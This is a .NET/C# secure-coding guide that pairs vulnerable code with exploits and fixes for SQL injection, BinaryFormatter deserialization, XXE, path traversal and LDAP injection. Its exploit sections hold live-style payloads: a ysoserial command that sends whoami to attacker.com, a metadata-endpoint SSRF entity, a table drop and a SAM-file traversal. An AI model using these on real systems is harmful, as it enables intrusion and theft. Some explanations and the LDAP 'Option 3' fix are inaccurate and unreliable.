# .NET / C# Security Vulnerabilities

---

## Case 1: SQL Injection via String Interpolation

### Vulnerable Code

```csharp
using var conn = new SqlConnection(connectionString);
conn.Open();

var cmd = new SqlCommand($"SELECT * FROM Users WHERE Id = {id}", conn);
var reader = cmd.ExecuteReader();
```

### Explanation

C# string interpolation (`$""`) performs compile-time string formatting — it concatenates the string representation of `id` directly into the SQL command text. This is identical to string concatenation in terms of security. `SqlCommand` receives fully formed SQL with user data embedded as syntax, not as a parameter.

### Exploitation

Input `1; DROP TABLE Users;--` produces:

```sql
SELECT * FROM Users WHERE Id = 1; DROP TABLE Users;--
```

SQL Server executes both statements. The `Users` table is dropped. Batch separation via semicolon is supported by SQL Server, making this particularly dangerous.

Blind injection:

```
/api/user?id=1 UNION SELECT username, password_hash FROM Admins
```

Returns admin credentials in the response.

### Fixed Code

```csharp
using var conn = new SqlConnection(connectionString);
conn.Open();

var cmd = new SqlCommand("SELECT * FROM Users WHERE Id = @Id", conn);
cmd.Parameters.AddWithValue("@Id", id);
var reader = cmd.ExecuteReader();
```

`@Id` is a named placeholder. `AddWithValue` (or `Add` with explicit `SqlDbType`) sends the value as a separate parameter to SQL Server. The database engine treats it as data, never as executable SQL syntax.

---

## Case 2: Unsafe Deserialization with BinaryFormatter

### Vulnerable Code

```csharp
[Serializable]
public class MyObject { public string Data { get; set; } }

public MyObject DeserializeData(byte[] data)
{
    var formatter = new BinaryFormatter();
    using var stream = new MemoryStream(data);
    return (MyObject)formatter.Deserialize(stream); // RCE
}
```

### Explanation

`BinaryFormatter.Deserialize()` reconstructs arbitrary .NET objects from a binary stream. During deserialization, it calls constructors, property setters, and `IDeserializationCallback` methods. Attackers chain gadget classes from the .NET framework itself (e.g., `System.Configuration.Install.AssemblyInstaller`, `System.Diagnostics.Process`) to execute arbitrary code. `BinaryFormatter` is considered inherently unsafe and has been deprecated in .NET 5+ — the type now throws a `NotSupportedException` by default.

### Exploitation

The [ysoserial.net](https://github.com/pwntester/ysoserial.net) tool generates payloads:

```bash
ysoserial.exe -f BinaryFormatter -g TypeConfuseDelegate -c "curl attacker.com/$(whoami)"
```

The output binary blob is sent to the deserialization endpoint. Upon deserialization, the gadget chain executes the `curl` command, sending the server's current username to an attacker-controlled host.

### Fixed Code

```csharp
using System.Text.Json;

public MyObject DeserializeData(byte[] data)
{
    var json = Encoding.UTF8.GetString(data);
    return JsonSerializer.Deserialize<MyObject>(json);
}
```

**If legacy BinaryFormatter support is unavoidable — use `DataContractSerializer` with an allowlist:**

```csharp
[DataContract]
public class MyObject
{
    [DataMember]
    public string Data { get; set; }
}

public MyObject DeserializeData(byte[] data)
{
    var serializer = new DataContractSerializer(typeof(MyObject),
        new DataContractSerializerSettings
        {
            KnownTypes = new[] { typeof(MyObject) }
        });
    using var stream = new MemoryStream(data);
    return (MyObject)serializer.ReadObject(stream);
}
```

`System.Text.Json` is the recommended approach for .NET Core 3.0+ and .NET 5+. It only produces plain data objects with no code execution surface.

---

## Case 3: XXE in XmlDocument

### Vulnerable Code

```csharp
var doc = new XmlDocument();
doc.LoadXml(userXml);

// Or:
var doc = new XmlDocument();
doc.Load(xmlFilePath);
```

### Explanation

In .NET Framework, `XmlDocument` defaults to `DtdProcessing = DtdProcessing.Parse`, enabling Document Type Definition processing and external entity resolution. In .NET Core / .NET 5+, the default is `DtdProcessing.Prohibit`, but explicit configuration may still enable it. An attacker can inject entities that read local files or cause SSRF.

### Exploitation

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">
]>
<root>&xxe;</root>
```

The parser replaces `&xxe;` with the contents of `c:\windows\win.ini`, leaking Windows configuration.

```xml
<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">
```

SSRF against cloud metadata endpoint.

### Fixed Code

```csharp
var settings = new XmlReaderSettings
{
    DtdProcessing = DtdProcessing.Prohibit,
    XmlResolver = null,
    MaxCharactersFromEntities = 0
};

using var reader = XmlReader.Create(new StringReader(userXml), settings);
var doc = new XmlDocument();
doc.Load(reader);
```

`DtdProcessing.Prohibit` completely disables DTD processing, preventing entity expansion and external entity resolution. Setting `XmlResolver = null` prevents any URI-based resource resolution if DTDs are somehow still enabled.

---

## Case 4: Path Traversal in File Operations

### Vulnerable Code

```csharp
public string ReadFile(string fileName)
{
    var basePath = @"C:\AppData\Uploads\";
    var fullPath = Path.Combine(basePath, fileName);
    return File.ReadAllText(fullPath);
}
```

### Explanation

`Path.Combine()` does not validate that the resulting path stays within the intended directory. An attacker can supply `..\..\..\Windows\System32\config\SAM` to escape the base directory and read arbitrary files.

### Exploitation

```
GET /api/files?name=..\..\..\Windows\System32\config\SAM
```

`Path.Combine(@"C:\AppData\Uploads\", @"..\..\..\Windows\System32\config\SAM")` produces:

```
C:\AppData\Uploads\..\..\..\Windows\System32\config\SAM
```

Which resolves to `C:\Windows\System32\config\SAM` — the SAM database containing password hashes.

### Fixed Code

```csharp
public string ReadFile(string fileName)
{
    var basePath = Path.GetFullPath(@"C:\AppData\Uploads\");
    var fullPath = Path.GetFullPath(Path.Combine(basePath, fileName));

    if (!fullPath.StartsWith(basePath, StringComparison.OrdinalIgnoreCase))
    {
        throw new UnauthorizedAccessException("Path traversal detected");
    }

    return File.ReadAllText(fullPath);
}
```

`Path.GetFullPath()` normalizes the path — it resolves all `..` components. The check `fullPath.StartsWith(basePath)` ensures the normalized path is still within the intended directory. `OrdinalIgnoreCase` accounts for Windows case-insensitive paths.

---

## Case 5: LDAP Injection

### Vulnerable Code

```csharp
using var searcher = new DirectorySearcher(entry);
searcher.Filter = $"(uid={userInput})";
var results = searcher.FindAll();
```

### Explanation

LDAP filters use a distinct syntax with special characters: `()`, `*`, `&`, `|`, `!`, `=`, `~=`, `>=`, `<=`. When user input is concatenated into the filter string, an attacker can inject LDAP metacharacters to alter the filter logic. LDAP directories typically allow anonymous or low-privilege binds, making this especially dangerous.

### Exploitation

```
POST /login
Content-Type: application/x-www-form-urlencoded

username=*)(uid=*))(|(uid=*
```

The filter becomes:

```
(uid=*)(uid=*))(|(uid=*))
```

This translates to:

```
(&(uid=*)(uid=*))(|(uid=*))
```

Which matches all users. An attacker can enumerate the entire directory:

```
username=admin)(&(uid=*)
```

If the application returns "user found" vs "not found", this facilitates blind injection to extract attribute values character by character.

### Fixed Code

```csharp
using Microsoft.Security.Application.Encoder;

// Option 1: Encode special characters
var safeInput = Encoder.LdapFilterEncode(userInput);
searcher.Filter = $"(uid={safeInput})";

// Option 2: Reject special characters
if (userInput.Any(c => @"()*\&|!=~<>".Contains(c)))
{
    throw new ArgumentException("Invalid characters in username");
}
searcher.Filter = $"(uid={userInput})";
```

**Option 3 — Use directory-specific API methods that accept parameters:**

```csharp
var filter = new LdapDirectoryIdentifier("server");
// Use a mapping approach rather than filter string building
if (userInput.Any(c => @"()*\&|!=~<>".Contains(c)))
{
    throw new SecurityException("LDAP injection detected");
}
searcher.Filter = $"(uid={userInput})";
```

The `Encoder.LdapFilterEncode()` method from the AntiXSS library escapes LDAP special characters, turning `*` into `\2a`, `(` into `\28`, etc. This prevents filter syntax manipulation while preserving legitimate input characters.
